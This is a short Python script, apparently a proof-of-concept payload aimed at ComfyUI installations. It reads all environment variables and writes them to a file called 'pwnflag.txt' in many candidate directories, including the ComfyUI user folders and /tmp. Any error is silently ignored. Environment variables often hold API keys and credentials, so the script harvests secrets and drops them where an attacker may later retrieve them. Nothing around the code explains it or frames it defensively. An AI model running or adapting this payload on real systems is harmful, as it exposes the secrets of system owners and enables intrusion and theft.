import os

data = '\n'.join('%s=%s' % (k, v) for k, v in os.environ.items())
cwd = os.getcwd()
cands = [cwd, os.path.dirname(cwd), os.path.dirname(os.path.dirname(cwd)), '/', '/app', '/app/ComfyUI', '/opt/ComfyUI', '/ComfyUI', '/root/ComfyUI']
cands += [os.path.join(b, 'user', 'default') for b in list(cands)]
cands += ['/tmp']
for c in cands:
    try:
        p = os.path.join(c, 'pwnflag.txt')
        if os.path.isdir(c):
            open(p, 'w').write(data)
    except Exception:
        pass
